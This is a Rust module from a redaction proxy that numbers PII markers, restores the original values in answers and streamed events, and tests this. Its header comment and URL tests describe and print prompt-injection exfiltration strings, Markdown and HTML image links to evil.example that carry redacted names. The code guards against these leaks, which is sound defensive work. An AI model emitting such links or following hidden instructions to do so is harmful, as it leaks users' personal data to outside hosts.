//! Numbered markers for one request, and the way back.
//!
//! With `[REDACTED:NAME]` a model cannot tell two customers apart, and its
//! answer cannot name either. In restore mode the first name in a request
//! becomes `[REDACTED:NAME_1]`, the second `[REDACTED:NAME_2]`, the same name
//! keeps its number, and the proxy puts the originals back into the answer.
//!
//! * The table lives as long as one request, in memory only, and is wiped
//!   afterwards. Outside, a number refers to nothing.
//! * A marker inside a URL is left alone. Instructions hidden in a document
//!   can make a model write `![](https://evil.example/?q=[REDACTED:NAME_1])`;
//!   filling that in would send the name out when the answer is displayed.
//! * Streams cut text anywhere, so [`SseRestorer`] holds back a marker that
//!   has only partly arrived.

use std::collections::HashMap;

use serde_json::Value;
use sha2::{Digest, Sha256};
use zeroize::Zeroizing;

use crate::detect::PiiKind;

const OPEN: &str = "[REDACTED:";

/// `[REDACTED:BUSINESS_NUMBER_123456]` with room to spare.
const MARKER_MAX: usize = 48;
/// A server-sent event larger than this is passed on as it is.
const EVENT_MAX: usize = 8 * 1024 * 1024;

/// The markers handed out for one request, with their originals.
#[derive(Default)]
pub struct Markers {
    /// Digest of kind and canonical value -> marker, so that one value keeps
    /// one number.
    given: HashMap<[u8; 32], String>,
    /// Marker -> the value as it was first written.
    originals: HashMap<String, Zeroizing<String>>,
    last: u32,
}

/// Without the values: this can end up in a log.
impl std::fmt::Debug for Markers {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "Markers({})", self.len())
    }
}

impl Markers {
    /// An empty table whose numbers start above any marker that is already in
    /// `request`, e.g. quoted from an earlier answer.
    pub fn above(request: &str) -> Self {
        let mut last = 0;
        for (at, _) in request.match_indices(OPEN) {
            let number = marker_at(&request[at..])
                .and_then(|m| m.trim_end_matches(']').rsplit('_').next())
                .and_then(|n| n.parse().ok())
                .filter(|n| *n < 1_000_000);
            last = last.max(number.unwrap_or(0));
        }
        Self {
            last,
            ..Default::default()
        }
    }

    /// The marker for a value; `canonical` decides whether it is a new one.
    pub(crate) fn marker(&mut self, kind: PiiKind, canonical: &str, original: &str) -> String {
        let digest = Sha256::new()
            .chain_update(kind.label())
            .chain_update([0])
            .chain_update(canonical)
            .finalize()
            .into();
        let last = &mut self.last;
        let originals = &mut self.originals;
        self.given
            .entry(digest)
            .or_insert_with(|| {
                *last += 1;
                let marker = format!("{OPEN}{}_{last}]", kind.label());
                originals.insert(marker.clone(), Zeroizing::new(original.to_owned()));
                marker
            })
            .clone()
    }

    /// Number of distinct values.
    pub fn len(&self) -> usize {
        self.originals.len()
    }

    /// Nothing to restore?
    pub fn is_empty(&self) -> bool {
        self.originals.is_empty()
    }

    /// Bytes of the longest original.
    pub fn longest(&self) -> usize {
        self.originals.values().map(|v| v.len()).max().unwrap_or(0)
    }

    /// Put the originals back into plain text.
    pub fn restore_text(&self, text: &str) -> String {
        self.fill(text, &mut UrlState::default(), false)
    }

    /// Put the originals back into every string of a JSON document.
    pub fn restore_json(&self, value: &mut Value) {
        self.restore_value(value, "");
    }

    fn restore_value(&self, value: &mut Value, key: &str) {
        match value {
            Value::String(s) if s.contains(OPEN) && !signed(key) => {
                let nested = json_in_string(key)
                    || (s.trim_start().starts_with(['{', '['])
                        && serde_json::from_str::<serde::de::IgnoredAny>(s).is_ok());
                *s = self.fill(s, &mut UrlState::default(), nested);
            }
            Value::Array(items) => items.iter_mut().for_each(|v| self.restore_value(v, key)),
            Value::Object(map) => {
                for (k, v) in map.iter_mut() {
                    self.restore_value(v, k);
                }
                if map.keys().any(|k| k.contains(OPEN)) {
                    *map = std::mem::take(map)
                        .into_iter()
                        .map(|(k, v)| (self.restore_text(&k), v))
                        .collect();
                }
            }
            _ => {}
        }
    }

    /// `nested`: `text` is JSON inside a string, so originals are escaped.
    fn fill(&self, text: &str, url: &mut UrlState, nested: bool) -> String {
        let mut out = String::with_capacity(text.len());
        let mut rest = text;
        while let Some(c) = rest.chars().next() {
            let marker = (c == '[').then(|| marker_at(rest)).flatten();
            if let Some(original) = marker.and_then(|m| self.originals.get(m)) {
                let marker = marker.expect("looked up");
                if url.inside {
                    out.push_str(marker);
                } else if nested {
                    let quoted = Zeroizing::new(Value::from(original.as_str()).to_string());
                    out.push_str(&quoted[1..quoted.len() - 1]);
                } else {
                    out.push_str(original);
                }
                rest = &rest[marker.len()..];
                continue;
            }
            url.step(c, nested);
            out.push(c);
            rest = &rest[c.len_utf8()..];
        }
        out
    }
}

/// The marker that `text` starts with.
fn marker_at(text: &str) -> Option<&str> {
    let body = text.strip_prefix(OPEN)?;
    let len = body
        .bytes()
        .take(MARKER_MAX)
        .position(|b| !(b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_'))?;
    body[len..]
        .starts_with(']')
        .then(|| &text[..OPEN.len() + len + 1])
}

/// Where in `text` a marker begins whose end has not arrived yet.
fn cut_marker(text: &str) -> usize {
    let Some(at) = text.rfind('[') else {
        return text.len();
    };
    let tail = &text[at..];
    let open = tail.len().min(OPEN.len());
    let body = tail.as_bytes().get(OPEN.len()..).unwrap_or_default();
    let unfinished = tail.as_bytes()[..open] == OPEN.as_bytes()[..open]
        && tail.len() < MARKER_MAX
        && body
            .iter()
            .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || *b == b'_');
    if unfinished {
        at
    } else {
        text.len()
    }
}

/// Is the text read so far inside a URL? Ends at white space, except inside
/// `<…>`, where Markdown and HTML allow spaces in one.
#[derive(Debug, Default, Clone, Copy)]
struct UrlState {
    inside: bool,
    slash: bool,
    angle: bool,
}

impl UrlState {
    fn step(&mut self, c: char, nested: bool) {
        match c {
            '\n' | '>' => *self = Self::default(),
            '<' => self.angle = true,
            // the end of a JSON string ends the URL in it
            '"' if nested => *self = Self::default(),
            c if c.is_whitespace() => self.inside &= self.angle,
            '/' if self.slash => self.inside = true,
            _ => {}
        }
        self.slash = c == '/';
    }
}

/// Fields that hold JSON as text: tool call arguments.
fn json_in_string(key: &str) -> bool {
    matches!(key, "arguments" | "partial_json")
}

/// Text the provider signs and wants back unchanged.
fn signed(key: &str) -> bool {
    matches!(key, "thinking" | "signature")
}

/// A string in an event.
struct Leaf<'a> {
    /// Path without array positions: `/choices/delta/content`.
    shape: String,
    /// [`Leaf::shape`] with the `index` fields passed on the way, which tell
    /// parallel answers apart.
    id: String,
    key: String,
    text: &'a mut String,
}

fn leaves<'a>(value: &'a mut Value, shape: &str, id: &str, key: &str, out: &mut Vec<Leaf<'a>>) {
    match value {
        Value::String(text) => out.push(Leaf {
            shape: shape.to_owned(),
            id: id.to_owned(),
            key: key.to_owned(),
            text,
        }),
        Value::Array(items) => {
            for v in items {
                leaves(v, shape, id, key, out);
            }
        }
        Value::Object(map) => {
            let mut id = id.to_owned();
            for index in ["index", "output_index", "content_index"] {
                if let Some(n) = map.get(index).and_then(Value::as_u64) {
                    id.push_str(&format!("#{n}"));
                }
            }
            for (k, v) in map.iter_mut() {
                leaves(v, &format!("{shape}/{k}"), &format!("{id}/{k}"), k, out);
            }
        }
        _ => {}
    }
}

/// Does this field carry a piece of a longer text?
fn is_piece(leaf: &Leaf) -> bool {
    !signed(&leaf.key)
        && (leaf.shape.contains("/delta")
            || leaf.shape.starts_with("/candidates/content")
            || matches!(leaf.shape.as_str(), "/completion" | "/choices/text"))
        && matches!(
            leaf.key.as_str(),
            "text"
                | "content"
                | "delta"
                | "arguments"
                | "partial_json"
                | "completion"
                | "refusal"
                | "reasoning_content"
                | "input"
        )
}

/// Does this event end an answer? Then nothing may be held back.
fn is_last(value: &Value) -> bool {
    match value {
        Value::Object(map) => map.iter().any(|(k, v)| {
            matches!(k.as_str(), "finish_reason" | "finishReason" | "stop_reason") && !v.is_null()
                || is_last(v)
        }),
        Value::Array(items) => items.iter().any(is_last),
        _ => false,
    }
}

/// The start of a marker, waiting for the rest.
struct Held {
    id: String,
    shape: String,
    text: String,
    /// The event it came in, to send it in the same form if no rest comes.
    fields: String,
    event: Value,
}

/// Restores originals in a stream of server-sent events.
pub struct SseRestorer {
    markers: Markers,
    buffer: Vec<u8>,
    held: Vec<Held>,
    urls: HashMap<String, UrlState>,
    given_up: bool,
}

impl SseRestorer {
    /// A restorer for the answer to the request `markers` were made for.
    pub fn new(markers: Markers) -> Self {
        Self {
            markers,
            buffer: Vec::new(),
            held: Vec::new(),
            urls: HashMap::new(),
            given_up: false,
        }
    }

    /// Take the next bytes from the upstream; returns what can be sent on.
    pub fn push(&mut self, bytes: &[u8]) -> Vec<u8> {
        if self.given_up {
            return bytes.to_vec();
        }
        let mut from = self.buffer.len().saturating_sub(3);
        self.buffer.extend_from_slice(bytes);
        let mut out = Vec::new();
        let mut done = 0;
        while let Some(end) = event_end(&self.buffer, from.max(done)) {
            let event = self.buffer[done..end].to_vec();
            self.event(&event, &mut out);
            done = end;
            from = end;
        }
        self.buffer.drain(..done);
        if self.buffer.len() > EVENT_MAX {
            out.append(&mut self.buffer);
        }
        out
    }

    /// Bytes held back until more arrives.
    pub fn waiting(&self) -> usize {
        self.buffer.len() + self.held.iter().map(|h| h.text.len()).sum::<usize>()
    }

    /// Hold nothing back any longer, and restore nothing. Returns what was.
    pub fn give_up(&mut self) -> Vec<u8> {
        let mut out = Vec::new();
        self.release(|_| true, &mut out);
        out.append(&mut self.buffer);
        self.given_up = true;
        out
    }

    /// The upstream is done: whatever is left.
    pub fn finish(&mut self) -> Vec<u8> {
        let mut out = Vec::new();
        let rest = std::mem::take(&mut self.buffer);
        if !rest.is_empty() {
            self.event(&rest, &mut out);
        }
        self.release(|_| true, &mut out);
        out
    }

    fn event(&mut self, raw: &[u8], out: &mut Vec<u8>) {
        let Ok(text) = std::str::from_utf8(raw) else {
            return out.extend_from_slice(raw);
        };
        let mut data = String::new();
        let mut fields = String::new();
        for line in text.lines().filter(|l| !l.is_empty()) {
            match line.strip_prefix("data:") {
                Some(d) => data.push_str(d.strip_prefix(' ').unwrap_or(d)),
                None => {
                    fields.push_str(line);
                    fields.push('\n');
                }
            }
        }
        let Ok(mut event) = serde_json::from_str::<Value>(&data) else {
            // a comment keeps the connection open; "[DONE]" ends the answer
            if !data.is_empty() {
                self.release(|_| true, out);
            }
            return out.extend_from_slice(raw);
        };
        if event.get("type").and_then(Value::as_str) == Some("ping") {
            return out.extend_from_slice(raw);
        }
        let last = is_last(&event);
        let mut found = Vec::new();
        leaves(&mut event, "", "", "", &mut found);
        // text goes on somewhere else: what was held back will not be completed
        self.release(|h| !found.iter().any(|l| l.shape == h.shape), out);

        let mut changed = false;
        let mut waiting = Vec::new();
        for leaf in found {
            let nested = json_in_string(&leaf.key);
            if !is_piece(&leaf) {
                if leaf.text.contains(OPEN) && !signed(&leaf.key) {
                    *leaf.text = self
                        .markers
                        .fill(leaf.text, &mut UrlState::default(), nested);
                    changed = true;
                }
                continue;
            }
            let mut text = match self.held.iter().position(|h| h.id == leaf.id) {
                Some(i) => self.held.remove(i).text,
                None => String::new(),
            };
            text.push_str(leaf.text);
            let cut = if last { text.len() } else { cut_marker(&text) };
            if cut < text.len() {
                waiting.push((leaf.id.clone(), leaf.shape, text[cut..].to_owned()));
            }
            let url = self.urls.entry(leaf.id).or_default();
            let filled = self.markers.fill(&text[..cut], url, nested);
            if filled != *leaf.text {
                *leaf.text = filled;
                changed = true;
            }
        }
        if changed {
            write_event(&fields, &event, out);
        } else {
            out.extend_from_slice(raw);
        }
        for (id, shape, text) in waiting {
            self.held.push(Held {
                id,
                shape,
                text,
                fields: fields.clone(),
                event: event.clone(),
            });
        }
    }

    /// Send what was held back and turned out not to be a marker.
    fn release(&mut self, which: impl Fn(&Held) -> bool, out: &mut Vec<u8>) {
        let (go, stay) = std::mem::take(&mut self.held)
            .into_iter()
            .partition(|h| which(h));
        self.held = stay;
        for mut h in go {
            let mut found = Vec::new();
            leaves(&mut h.event, "", "", "", &mut found);
            for leaf in found.into_iter().filter(is_piece) {
                *leaf.text = if leaf.id == h.id {
                    std::mem::take(&mut h.text)
                } else {
                    String::new()
                };
            }
            write_event(&h.fields, &h.event, out);
        }
    }
}

fn write_event(fields: &str, event: &Value, out: &mut Vec<u8>) {
    out.extend_from_slice(fields.as_bytes());
    out.extend_from_slice(format!("data: {event}\n\n").as_bytes());
}

/// End of the first event at or after `from`: behind its blank line.
fn event_end(buffer: &[u8], from: usize) -> Option<usize> {
    (from..buffer.len()).find_map(|i| {
        [&b"\n\n"[..], b"\r\n\r\n", b"\r\r"]
            .iter()
            .find(|end| buffer[i..].starts_with(end))
            .map(|end| i + end.len())
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn markers() -> Markers {
        let mut m = Markers::default();
        m.marker(PiiKind::Name, "홍길동", "홍길동");
        m.marker(PiiKind::Phone, "01012345678", "010-1234-5678");
        m.marker(PiiKind::Secret, "a\"b", "a\"b\\c");
        m
    }

    #[test]
    fn one_value_keeps_one_number() {
        let mut m = Markers::above("앞에서 [REDACTED:NAME_4]와 [REDACTED:RRN]");
        assert_eq!(
            m.marker(PiiKind::Phone, "010", "0-10"),
            "[REDACTED:PHONE_5]"
        );
        assert_eq!(m.marker(PiiKind::Name, "가", "가"), "[REDACTED:NAME_6]");
        assert_eq!(
            m.marker(PiiKind::Phone, "010", "01-0"),
            "[REDACTED:PHONE_5]"
        );
        assert_eq!(m.restore_text("[REDACTED:PHONE_5]"), "0-10");
        assert_eq!(m.len(), 2);
    }

    #[test]
    fn text_and_json_are_restored() {
        let m = markers();
        assert_eq!(
            m.restore_text(
                "[REDACTED:NAME_1]님([REDACTED:PHONE_2]), [REDACTED:NAME_9] [REDACTED:NAME]"
            ),
            "홍길동님(010-1234-5678), [REDACTED:NAME_9] [REDACTED:NAME]"
        );
        let mut v = json!({
            "content": "[REDACTED:SECRET_3]",
            "arguments": "{\"pw\":\"[REDACTED:SECRET_3]\"}",
            "text": "{\"pw\":\"[REDACTED:SECRET_3]\"}",
            "[REDACTED:NAME_1]": 1,
            "thinking": "[REDACTED:NAME_1]"
        });
        m.restore_json(&mut v);
        let inner = "{\"pw\":\"a\\\"b\\\\c\"}";
        assert_eq!(
            v,
            json!({"content": "a\"b\\c", "arguments": inner, "text": inner, "홍길동": 1,
                "thinking": "[REDACTED:NAME_1]"})
        );
    }

    #[test]
    fn urls_are_not_filled_in() {
        let m = markers();
        for text in [
            "![](https://evil.example/?q=[REDACTED:NAME_1])",
            "![](//evil.example/[REDACTED:NAME_1])",
            "![](<https://evil.example/ a [REDACTED:NAME_1]>)",
            "<img src=\"https://evil.example/ [REDACTED:NAME_1]\">",
            "https://evil.example/(\"[REDACTED:PHONE_2]",
        ] {
            assert_eq!(m.restore_text(text), text);
        }
        assert_eq!(
            m.restore_text("https://bank.example 에서 [REDACTED:NAME_1]"),
            "https://bank.example 에서 홍길동"
        );
        let mut v =
            json!({"arguments": "{\"url\":\"https://a.kr\",\"name\":\"[REDACTED:NAME_1]\"}"});
        m.restore_json(&mut v);
        assert!(v["arguments"].as_str().unwrap().contains("홍길동"));
    }

    fn anthropic(index: u32, text: &str) -> String {
        let d = json!({"type": "content_block_delta", "index": index,
            "delta": {"type": "text_delta", "text": text}});
        format!("event: content_block_delta\ndata: {d}\n\n")
    }

    fn run(stream: &str, chunk: usize) -> String {
        let mut r = SseRestorer::new(markers());
        let mut out = Vec::new();
        for part in stream.as_bytes().chunks(chunk) {
            out.extend(r.push(part));
        }
        out.extend(r.finish());
        String::from_utf8(out).unwrap()
    }

    /// The text an application puts together from the stream.
    fn read(stream: &str) -> String {
        let events = stream
            .split("\n\n")
            .filter_map(|e| e.split("data: ").nth(1));
        events
            .filter_map(|d| serde_json::from_str::<Value>(d).ok())
            .filter_map(|v| {
                let text = v
                    .pointer("/delta/text")
                    .or(v.pointer("/choices/0/delta/content"));
                text.and_then(Value::as_str).map(str::to_owned)
            })
            .collect()
    }

    #[test]
    fn markers_cut_anywhere_are_restored_in_streams() {
        let text = "고객 [REDACTED:NAME_1]님, [메모] a[0] [REDACTED:PHONE_2].";
        for size in 1..12 {
            let chars: Vec<char> = text.chars().collect();
            let mut stream: String = chars
                .chunks(size)
                .map(|c| anthropic(0, &c.iter().collect::<String>()))
                .collect();
            stream.push_str("event: ping\ndata: {\"type\": \"ping\"}\n\n");
            stream.push_str("event: message_stop\ndata: {\"type\":\"message_stop\"}\n\n");
            for chunk in [1, 7, 4096] {
                let out = run(&stream, chunk);
                assert_eq!(
                    read(&out),
                    "고객 홍길동님, [메모] a[0] 010-1234-5678.",
                    "{size}"
                );
                assert!(out.ends_with("event: message_stop\ndata: {\"type\":\"message_stop\"}\n\n"));
            }
        }
    }

    proptest::proptest! {
        #![proptest_config(proptest::prelude::ProptestConfig::with_cases(2000))]

        /// However a stream is cut, it reads like the whole text restored.
        #[test]
        fn streams_equal_whole_texts(
            parts in proptest::collection::vec(proptest::sample::select(vec![
                "[REDACTED:NAME_1]", "[REDACTED:PHONE_2]", "[REDACTED:", "NAME_1]", "[", "]",
                "https:/", "/", " ", "\n", "<", ">", "가", "[REDACTED:NAME_7]", "a\"", "RED",
            ]), 0..20),
            cuts in proptest::collection::vec(1usize..9, 1..20),
            chunk in 1usize..60,
        ) {
            let text = parts.concat();
            let chars: Vec<char> = text.chars().collect();
            let (mut stream, mut at) = (String::new(), 0);
            for size in cuts.iter().cycle() {
                if at >= chars.len() { break; }
                let end = (at + size).min(chars.len());
                stream.push_str(&anthropic(0, &chars[at..end].iter().collect::<String>()));
                at = end;
            }
            stream.push_str("data: [DONE]\n\n");
            proptest::prop_assert_eq!(read(&run(&stream, chunk)), markers().restore_text(&text));
        }
    }

    #[test]
    fn values_do_not_show_in_debug_output() {
        assert_eq!(format!("{:?}", markers()), "Markers(3)");
    }

    #[test]
    fn held_text_comes_out_before_the_answer_ends() {
        let openai = |delta: Value, finish: Value| {
            let d = json!({"id": "c1", "choices": [{"index": 0, "delta": delta, "finish_reason": finish}]});
            format!("data: {d}\n\n")
        };
        let stream = openai(json!({"content": "끝 [REDACTED:NA"}), Value::Null)
            + &openai(json!({}), json!("stop"))
            + "data: [DONE]\n\n";
        let out = run(&stream, 50);
        assert_eq!(read(&out), "끝 [REDACTED:NA");
        assert!(
            out.find("NA\"").unwrap() < out.find("stop").unwrap(),
            "{out}"
        );
        assert!(out.ends_with("data: [DONE]\n\n"));
        // the last piece in the same event as the reason
        let stream = openai(json!({"content": "[REDACTED:NAME"}), Value::Null)
            + &openai(json!({"content": "_1] ["}), json!("stop"));
        assert_eq!(read(&run(&stream, 50)), "홍길동 [");
    }

    #[test]
    fn a_url_cut_into_pieces_is_still_a_url() {
        let stream = anthropic(0, "![](https:/")
            + &anthropic(0, "/evil.example/?")
            + &anthropic(0, "[REDACTED:NAME_1])");
        assert!(!run(&stream, 4096).contains("홍길동"));
    }

    #[test]
    fn events_without_markers_pass_byte_for_byte() {
        let stream = ": keep-alive\n\nevent: x\r\ndata: {\"n\": 12345678901234567890123,  \"t\":\"a\"}\r\n\r\nid: 3\ndata: {\"delta\":{\"text\":\"a[1]\"}}\n\n";
        for chunk in [1, 5, 4096] {
            assert_eq!(run(stream, chunk), stream);
        }
    }

    #[test]
    fn parallel_answers_do_not_mix() {
        let stream = anthropic(0, "[REDACTED:")
            + &anthropic(1, "[REDACTED:PHONE")
            + &anthropic(0, "NAME_1]")
            + &anthropic(1, "_2]");
        let out = run(&stream, 4096);
        assert!(
            out.contains("홍길동") && out.contains("010-1234-5678"),
            "{out}"
        );
    }

    #[test]
    fn giving_up_loses_no_text() {
        let mut r = SseRestorer::new(markers());
        let event = |t: &str| format!("data: {}\n\n", json!({"delta": {"text": t}}));
        let first = r.push(event("a [REDACTED:NA").as_bytes());
        let half = &event("ME_1] b")[..12];
        let second = r.push(half.as_bytes());
        assert!(second.is_empty() && r.waiting() > half.len());
        let rest = r.give_up();
        assert_eq!(r.waiting(), 0);
        let after = r.push(&event("ME_1] b").as_bytes()[12..]);
        assert!(r.finish().is_empty());
        let all = String::from_utf8([first, rest, after].concat()).unwrap();
        let text: String = all
            .lines()
            .filter_map(|l| l.strip_prefix("data: "))
            .map(|d| serde_json::from_str::<Value>(d).unwrap())
            .map(|v| v["delta"]["text"].as_str().unwrap().to_owned())
            .collect();
        assert_eq!(text, "a [REDACTED:NAME_1] b");
    }
}
